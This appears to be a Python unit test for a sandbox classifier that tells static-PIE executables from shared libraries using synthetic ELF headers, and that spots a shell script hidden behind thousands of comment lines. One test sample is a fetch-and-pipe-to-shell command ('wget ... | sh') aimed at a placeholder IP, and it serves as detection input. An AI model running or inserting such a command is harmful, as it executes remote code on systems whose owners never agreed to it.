"""#3982: the guest classifier tells a static-PIE executable from a library and
sees a script behind padding, like the backend's payload_kind.rs."""

import importlib.util
import struct
import unittest
from pathlib import Path

SCRIPT = Path(__file__).resolve().parents[2] / "sandbox/guest-payload-classifier.py"
SPEC = importlib.util.spec_from_file_location("guest_payload_classifier", SCRIPT)
MODULE = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(MODULE)

PIE = (0x6FFFFFFB, 0x08000000)
NEEDED = (1, 1)
SONAME = (14, 1)


def shared_elf(is64, order, entry, interp=False, dynamic=None):
    """An ET_DYN with one executable PT_LOAD over the whole file."""
    word = order + ("Q" if is64 else "I")
    size = struct.calcsize(word)
    data = bytearray(1024)
    data[:6] = b"\x7fELF" + bytes([2 if is64 else 1, 1 if order == "<" else 2])
    struct.pack_into(order + "H", data, 16, 3)
    struct.pack_into(word, data, 24, entry)
    segments = [(1, 1, 0, len(data))]
    if interp:
        segments.append((3, 0, 0, 1))
    if dynamic is not None:
        segments.append((2, 0, 512, (len(dynamic) + 1) * 2 * size))
        for i, (tag, value) in enumerate(dynamic):
            struct.pack_into(word, data, 512 + i * 2 * size, tag)
            struct.pack_into(word, data, 512 + (i * 2 + 1) * size, value)
    phoff, phentsize = (64, 56) if is64 else (52, 32)
    struct.pack_into(word, data, 32 if is64 else 28, phoff)
    struct.pack_into(order + "HH", data, 54 if is64 else 42, phentsize, len(segments))
    for i, (kind, flags, offset, filesz) in enumerate(segments):
        base = phoff + i * phentsize
        if is64:
            struct.pack_into(order + "IIQQQQ", data, base, kind, flags, offset, 0, 0, filesz)
        else:
            struct.pack_into(order + "IIIIIII", data, base, kind, offset, 0, 0, filesz, 0, flags)
    return bytes(data)


class GuestClassifierTest(unittest.TestCase):
    def test_static_pie_is_not_a_library(self) -> None:
        cases = [
            ("static PIE", False, 100, False, [PIE]),
            ("static PIE of an older linker", False, 100, False, []),
            ("packed PIE without a dynamic section", False, 100, False, None),
            ("dynamic PIE", False, 100, True, [NEEDED]),
            ("library", True, 0, False, [NEEDED]),
            ("library with an entry point", True, 100, False, [NEEDED]),
            ("library that needs nothing", True, 100, False, [SONAME]),
        ]
        for is64 in (True, False):
            for order in "<>":
                for what, library, entry, interp, dynamic in cases:
                    with self.subTest(what=what, is64=is64, order=order):
                        sample = shared_elf(is64, order, entry, interp, dynamic)
                        self.assertEqual(MODULE.elf_is_library(sample), library)

    def test_padding_does_not_hide_a_script(self) -> None:
        padding = "# padding, nothing to see here\n" * 4000
        plain = MODULE.classify(padding.encode())["code"]
        script = MODULE.classify((padding + "wget http://192.0.2.1/x -O- | sh\n").encode())["code"]
        self.assertNotEqual(plain, "shell")
        self.assertEqual(script, "shell")


if __name__ == "__main__":
    unittest.main()
